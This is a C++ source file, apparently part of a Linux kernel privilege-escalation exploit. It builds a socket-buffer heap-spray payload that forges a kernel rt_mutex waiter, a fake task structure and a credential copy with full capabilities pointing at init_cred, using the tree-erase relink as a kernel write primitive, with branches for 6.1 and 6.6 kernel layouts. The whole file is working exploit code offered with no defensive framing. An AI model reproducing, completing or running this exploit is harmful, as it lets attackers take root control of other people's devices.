#include "memory/skb_payload_builder.hpp"

#include "kernel/constants.hpp"
#include "kernel/runtime_struct_offsets.h"
#include "kernel/target.h"
#include "profile/accessors.hpp"
#include "route/route_policy.hpp"
#include "session/exploit_session.hpp"
#include "support/bytes.hpp"
#include "support/logging.h"

#include <array>
#include <cstring>
#include <type_traits>

namespace lsprivilege::memory {
    namespace {
        /* The skb buffer is reallocated on every prepare pass, so the pointer
         * is read at each use instead of being bound once. */
        unsigned char *skb_buf() {
            return lsprivilege::session::g_exploit_session.heap.skb_buffer.get();
        }

        const profile::kernel_offsets *profile_values(void) {
            return session::g_exploit_session.profile.values();
        }

        int32_t fill_profile_cred_copy(unsigned char *p, size_t off) {
            const profile::kernel_offsets *v = profile_values();
            if (!v || !v->credential.copy_size || v->credential.copy_size > kernel::ORDER3_SIZE ||
                v->credential.usage_offset + sizeof(uint32_t) > v->credential.copy_size ||
                v->credential.caps_offset + v->credential.caps_count * sizeof(uint64_t) >
                v->credential.copy_size) {
                pr_error("credential copy profile is incomplete\n");
                return 0;
            }
            unsigned char *c = p + off;
            memset(c, 0, v->credential.copy_size);
            support::put32(c, v->credential.usage_offset, v->credential.usage_value);
            for (uint32_t i = 0; i < v->credential.caps_count; i++) {
                support::put64(c, v->credential.caps_offset + i * sizeof(uint64_t), v->credential.caps_value);
            }

            const std::array<uint32_t, 4> ref_offsets = {
                v->credential.ref0_offset, v->credential.ref1_offset,
                v->credential.ref2_offset, v->credential.ref3_offset,
            };
            const std::array<uint64_t, 4> ref_images = {
                v->credential.ref0_image, v->credential.ref1_image,
                v->credential.ref2_image, v->credential.ref3_image,
            };
            if (v->credential.ref_count > ref_offsets.size()) {
                pr_error("credential reference count %u exceeds the %zu slots\n",
                         v->credential.ref_count, ref_offsets.size());
                return 0;
            }
            for (size_t i = 0; i < v->credential.ref_count; i++) {
                if (ref_offsets[i] + sizeof(uint64_t) > v->credential.copy_size) {
                    pr_error("credential reference %zu exceeds configured copy size\n", i);
                    return 0;
                }
                support::put64(c, ref_offsets[i],
                      session::g_exploit_session.addresses.data_alias(ref_images[i]));
            }
            return 1;
        }
    } // namespace

    int32_t prepare_skb_payload(uintptr_t base, const memory::WriteRequest *request) {
        memset(skb_buf(), 0, kernel::SKB_SEND_SIZE);

        const bool tcp_layout = route::route_capability(
            session::g_exploit_session.profile,
            [](auto policy) { return std::decay_t<decltype(policy)>::tcp_payload_layout; });
        long long payload_delta = tcp_layout ? 0 : kernel::SKB_DATA_DELTA;
        size_t chunk_bias = tcp_layout ? 0xe80 : static_cast<size_t>(kernel::SKB_FRAG_BIAS);
        size_t fake_task_off = tcp_layout ? kernel::TCP_FAKE_TASK_OFF : static_cast<size_t>(kernel::FAKE_TASK_OFF);

        uintptr_t payload_base = base + static_cast<uintptr_t>(payload_delta);

        (session::g_exploit_session.heap.current.fake_lock) = payload_base + kernel::LOCK_OFF;
        (session::g_exploit_session.heap.current.fake_w0) = payload_base + kernel::W0_OFF;
        (session::g_exploit_session.heap.current.fake_task) = payload_base + fake_task_off;
        uintptr_t default_fops = payload_base + kernel::FOPS_TABLE_OFF;
        uintptr_t credential_fops =
                payload_base + (tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF);
        memory::PayloadWriteLayout write_layout = payload_write_layout(
            request, base, default_fops, credential_fops,
            session::g_exploit_session.addresses.
            data_alias(session::g_exploit_session.addresses.init_cred_image_addr()));
        (session::g_exploit_session.heap.current.fake_parent) = write_layout.parent;
        (session::g_exploit_session.heap.current.fake_right) = write_layout.right;
        (session::g_exploit_session.heap.current.fake_left) = write_layout.left;
        (session::g_exploit_session.heap.current.fake_fops) = write_layout.fops;

        uintptr_t write_pc = (session::g_exploit_session.heap.current.fake_parent);
        uintptr_t write_right = (session::g_exploit_session.heap.current.fake_right);
        uintptr_t write_left = (session::g_exploit_session.heap.current.fake_left);
        /* Direct-map aliases (data_addr) resolve to the same physical pages and are
         * dereferenceable on every SoC — the tcp route already uses lsprivilege::profile::slide_init_task()
         * the same way for the on-stack waiter (upstream U01-D). */
        uint64_t waiter_task = lsprivilege::profile::slide_init_task();
        uint64_t task_group = lsprivilege::profile::slide_root_task_group();
        uint64_t pi_top_task = lsprivilege::profile::slide_init_task();

        const profile::kernel_offsets *v = profile_values();
        int32_t compact = session::g_exploit_session.profile.has_compact_waiter();

        for (size_t chunk = 0; chunk < kernel::SKB_SEND_SIZE; chunk += kernel::ORDER3_SIZE) {
            unsigned char *p = skb_buf() + chunk + chunk_bias;

            support::put32(p, kernel::LOCK_OFF + 0x00, 0);
            support::put64(p, kernel::LOCK_OFF + 0x08, (session::g_exploit_session.heap.current.fake_w0));
            support::put64(p, kernel::LOCK_OFF + 0x10, (session::g_exploit_session.heap.current.fake_w0));
            support::put64(p, kernel::LOCK_OFF + 0x18, (session::g_exploit_session.heap.current.fake_task) | 1);

            if (compact) {
                /* Words ride the erase relink: pc = value, rb_left = dest,
                 * rb_right = 0 or the one-child arm also clobbers *(value) with
                 * dest-8. Value 0 uses pc = dest-8 (stores 0 at *dest); pc = 0
                 * would leave the node parentless for enqueue_pi to trash
                 * fake_task. prio > 120 gates this erase. The relink's second
                 * write lands in *(value+8): cred image on W2, page rb_root at 0. */
                support::put64(p, kernel::W0_OFF + 0x00, 1); /* tree_entry.rb_parent_color */
                support::put64(p, kernel::W0_OFF + 0x08, 0); /* tree_entry.rb_right */
                support::put64(p, kernel::W0_OFF + 0x10, 0); /* tree_entry.rb_left */
                (void) encode_compact_waiter(
                    {
                        reinterpret_cast<std::byte *>(p + kernel::W0_OFF),
                        memory::kCompactWaiterBytes
                    },
                    *request, write_layout);
                support::put64(p, kernel::W0_OFF + 0x30, waiter_task); /* task */
                support::put64(p, kernel::W0_OFF + 0x38, (session::g_exploit_session.heap.current.fake_lock)); /* lock */
                support::put32(p, kernel::W0_OFF + 0x40, 0); /* wake_state */
                support::put32(p, kernel::W0_OFF + 0x44, kernel::FAKE_WAITER_PRIO); /* prio */
                support::put64(p, kernel::W0_OFF + 0x48, 0); /* deadline */
                support::put64(p, kernel::W0_OFF + 0x50, 0); /* ww_ctx */
            } else {
                /* 6.6 rt_mutex_waiter with rb_node tree/pi_tree */
                support::put64(p, kernel::W0_OFF + 0x00, 1);
                support::put64(p, kernel::W0_OFF + 0x08, 0);
                support::put64(p, kernel::W0_OFF + 0x10, 0);
                support::put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_TREE_PRIO_OFF, kernel::FAKE_WAITER_PRIO);
                support::put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_TREE_DEADLINE_OFF, 0);
                support::put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00, write_pc);
                support::put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, write_right);
                support::put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, write_left);
                support::put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_PRIO_OFF, kernel::FAKE_WAITER_PRIO);
                support::put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
                support::put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_TASK_OFF, waiter_task);
                support::put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_LOCK_OFF,
                      (session::g_exploit_session.heap.current.fake_lock));
                support::put32(p, kernel::W0_OFF + kernel::FAKE_WAITER_WAKE_STATE_OFF, 0);
                support::put64(p, kernel::W0_OFF + kernel::FAKE_WAITER_WW_CTX_OFF, 0);
            }

            /* Use runtime offsets for 6.1 compact; target.h constants for 6.6. */
            uint32_t ft_prio_off = compact
                                       ? v->task.prio
                                       : lsprivilege::profile::fake_task_prio_off();
            uint32_t ft_nprio_off = compact
                                        ? v->task.normal_prio
                                        : lsprivilege::profile::fake_task_normal_prio_off();
            uint32_t ft_tg_off = compact
                                     ? v->task.sched_task_group
                                     : lsprivilege::profile::fake_task_task_group_off();
            uint32_t ft_pi_lock_off = compact
                                          ? v->task.pi_lock
                                          : lsprivilege::profile::fake_task_pi_lock_off();
            uint32_t ft_pi_wait_off = compact
                                          ? v->task.pi_waiters
                                          : lsprivilege::profile::fake_task_pi_waiters_off();
            uint32_t ft_pi_top_off = compact
                                         ? v->task.pi_top_task
                                         : lsprivilege::profile::fake_task_pi_top_task_off();
            uint32_t ft_pi_blocked_off = compact
                                             ? v->task.pi_blocked_on
                                             : lsprivilege::profile::fake_task_pi_blocked_on_off();

            support::put32(p, fake_task_off + kernel::FAKE_TASK_USAGE_OFF, 0x100);
            support::put32(p, fake_task_off + ft_prio_off, kernel::FAKE_TASK_PRIO);
            support::put32(p, fake_task_off + ft_nprio_off, kernel::FAKE_TASK_PRIO);
            support::put32(p, fake_task_off + ft_pi_lock_off, 0);
            /* Empty PI waiters avoid tree rebalancing during reinsertion. */
            support::put64(p, fake_task_off + ft_pi_wait_off, 0);
            support::put64(p, fake_task_off + ft_pi_wait_off + 0x08, 0);
            support::put64(p, fake_task_off + ft_tg_off, task_group);
            support::put64(p, fake_task_off + ft_pi_top_off, pi_top_task);
            support::put64(p, fake_task_off + ft_pi_blocked_off, 0);

            support::put64(p, kernel::RIGHT_OFF + 0x00, (session::g_exploit_session.heap.current.fake_parent));
            support::put64(p, kernel::RIGHT_OFF + 0x08, 0);
            support::put64(p, kernel::RIGHT_OFF + 0x10, 0);

            support::put64(p, kernel::LEFT_OFF + 0x00, (session::g_exploit_session.heap.current.fake_parent));
            support::put64(p, kernel::LEFT_OFF + 0x08, 0);
            support::put64(p, kernel::LEFT_OFF + 0x10, 0);

            if (write_layout.needs_credential_copy &&
                !fill_profile_cred_copy(p, tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF)) {
                return 0;
            }
        }
        return 1;
    }
} // namespace lsprivilege::memory
